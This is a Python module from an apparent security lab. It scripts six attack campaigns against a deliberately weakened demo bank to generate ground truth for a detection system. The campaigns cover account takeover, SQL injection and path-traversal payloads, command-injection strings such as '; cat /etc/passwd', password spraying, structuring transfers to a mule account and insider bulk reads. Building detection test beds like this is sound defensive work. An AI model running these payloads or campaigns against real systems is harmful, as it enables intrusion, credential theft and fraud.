"""Live attack campaigns against the demo bank (C1-C6), mirroring the event-level lab scenarios.

Each function drives real HTTP requests through an AttackClient, which records every request as ground truth.
Detection is BankShield's job: nothing here asserts whether an attack was caught.

C2 and C4 are HELD OUT (lab decision 2026-12-26): run them for the live-vs-event comparison, never tune detection on them.

Assumes the demo bank runs with DEMOBANK_HARDENED=false (the weaknesses are the point of the exercise).
"""
from demobank.seed import MULE_ACCOUNT, N_CUSTOMERS, WEAK_PASSWORDS

HELD_OUT = ("C2", "C4")

SQLI_PAYLOADS = ["' OR '1'='1", "' UNION SELECT id, NULL, username, 0, password_hash FROM bank_users--",
                 "' OR 1=1--", "admin'--"]
TRAVERSAL_PAYLOADS = ["../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd", "/etc/bank/db-backup.conf"]
SCANNER_PROBES = [".env", ".git/config", "actuator/env", "phpinfo.php", "admin.php"]


def cust(i):
    return f"cust{i:03d}"


def acct(i):
    return f"ACC-{100000 + i - 1:06d}"


def passwd(i):
    """The seeded (weak) password for custNNN."""
    return WEAK_PASSWORDS[(i - 1) % len(WEAK_PASSWORDS)]


def _balance(client, campaign, step, i, source_ip=None):
    """Read a logged-in customer's own balance (counts as account discovery)."""
    status, body = client.act(campaign, step, "discovery", "T1087", "GET", "/api/v1/accounts",
                              source_ip=source_ip, username=cust(i), auth_as=cust(i))
    if isinstance(body, list):
        for a in body:
            if a["account_number"] == acct(i):
                return float(a["balance"])
    return 0.0


def _transfer(client, campaign, step, tactic, technique, i, amount, source_ip=None):
    return client.act(campaign, step, tactic, technique, "POST", "/api/v1/banking/transfer", source_ip=source_ip,
                      username=cust(i), auth_as=cust(i),
                      json={"source_account": acct(i), "destination_account": MULE_ACCOUNT, "amount": round(amount, 2)})


# ---------------------------------------------------------------- C1
def run_c1(client, rng):
    """Account takeover: recon, credential stuffing, login, admin probing, then drain the account."""
    victim = 1
    for p in SCANNER_PROBES[:4]:
        client.act("C1", "recon", "reconnaissance", "T1595", "GET", f"/{p}", headers={"User-Agent": "gobuster/3.5"})
    for n in range(8):
        client.login("C1", "credential_stuffing", "credential-access", "T1110.004", cust(victim), f"wrong{n}", store=False)
    client.login("C1", "successful_login", "initial-access", "T1078", cust(victim), passwd(victim))
    client.act("C1", "privilege_abuse", "privilege-escalation", "T1548", "GET", "/api/v1/admin/users", auth_as=cust(victim))
    balance = _balance(client, "C1", "enumerate", victim)
    if balance > 0:
        _transfer(client, "C1", "large_transfer", "impact", "T1657", victim, balance)


# ---------------------------------------------------------------- C2 (HELD OUT)
def run_c2(client, rng):
    """Web exploitation: scanning, SQL injection, a command-injection attempt, path traversal."""
    actor = 1
    for p in SCANNER_PROBES:
        client.act("C2", "scanning", "reconnaissance", "T1595.002", "GET", f"/{p}", headers={"User-Agent": "sqlmap/1.7.2#stable"})
    client.login("C2", "foothold", "initial-access", "T1078", cust(actor), passwd(actor))
    for payload in SQLI_PAYLOADS:
        client.act("C2", "sqli", "initial-access", "T1190", "GET", "/api/v1/statements/search",
                   params={"q": payload}, auth_as=cust(actor))
    # No command-injection endpoint exists on the demo bank, so this is an attempt only (documented limitation).
    for payload in ["; cat /etc/passwd", "$(whoami)", "| id"]:
        client.act("C2", "command_injection", "execution", "T1059", "GET", "/api/v1/export",
                   params={"param": payload}, auth_as=cust(actor), note="no command-injection endpoint; attempt only")
    for payload in TRAVERSAL_PAYLOADS:
        client.act("C2", "path_traversal", "collection", "T1083", "GET", "/api/v1/statements/download",
                   params={"file": payload}, auth_as=cust(actor))


# ---------------------------------------------------------------- C3
def run_c3(client, rng):
    """Password spraying: a few common passwords across many users, rotated over the available source IPs."""
    ips = client.source_ips
    sprayed = WEAK_PASSWORDS[:2]  # a couple of common guesses; some users will match, most will not
    j = 0
    for i in range(1, min(N_CUSTOMERS, 40) + 1):
        for pw in sprayed:
            client.login("C3", "spray", "credential-access", "T1110.003", cust(i), pw,
                         source_ip=ips[j % len(ips)], store=False)
            j += 1
    client.login("C3", "spray_success", "initial-access", "T1078", cust(1), passwd(1), source_ip=ips[0])


# ---------------------------------------------------------------- C4 (HELD OUT)
def run_c4(client, rng):
    """Structuring: several transfers just under the 10,000 limit into one mule account."""
    made = 0
    for i in range(2, N_CUSTOMERS + 1):
        if made >= 6:
            break
        if client.login("C4", "login", "initial-access", "T1078", cust(i), passwd(i))[0] != 200:
            continue
        if _balance(client, "C4", "enumerate", i) >= 9900:
            amount = round(rng.uniform(9000, 9900), 2)
            if _transfer(client, "C4", "structured_transfers", "impact", "T1657", i, amount)[0] == 200:
                made += 1


# ---------------------------------------------------------------- C5
def run_c5(client, rng):
    """Impossible-travel takeover: the same user logs in from two far-apart source IPs, then moves money.

    Geo is not carried in the bank's events; the impossible-travel rule (P3) will map these source IPs to locations.
    """
    victim = 5
    ips = client.source_ips
    far = ips[-1] if len(ips) > 1 else ips[0]
    client.login("C5", "home_login", "initial-access", "T1078", cust(victim), passwd(victim), source_ip=ips[0])
    client.login("C5", "remote_login", "initial-access", "T1078", cust(victim), passwd(victim), source_ip=far)
    balance = _balance(client, "C5", "enumerate", victim, source_ip=far)
    if balance > 0:
        _transfer(client, "C5", "transfer", "impact", "T1657", victim, min(balance, 8000.0), source_ip=far)


# ---------------------------------------------------------------- C6
def run_c6(client, rng):
    """Insider bulk access: a privileged account reads many customer records, then pulls the user list."""
    status, body = client.login("C6", "off_hours_login", "initial-access", "T1078", "bankadmin", "admin-demo-1")
    if status != 200:
        return
    for i in range(1, 31):
        client.act("C6", "bulk_access", "collection", "T1530", "GET", f"/api/v1/accounts/{acct(i)}/balance",
                   username="bankadmin", auth_as="bankadmin")
    # No bulk-export endpoint; the admin user list is the largest single read available.
    client.act("C6", "export", "exfiltration", "T1567", "GET", "/api/v1/admin/users",
               username="bankadmin", auth_as="bankadmin", note="no export endpoint; admin user list is the bulk pull")


CAMPAIGNS = {"C1": run_c1, "C2": run_c2, "C3": run_c3, "C4": run_c4, "C5": run_c5, "C6": run_c6}
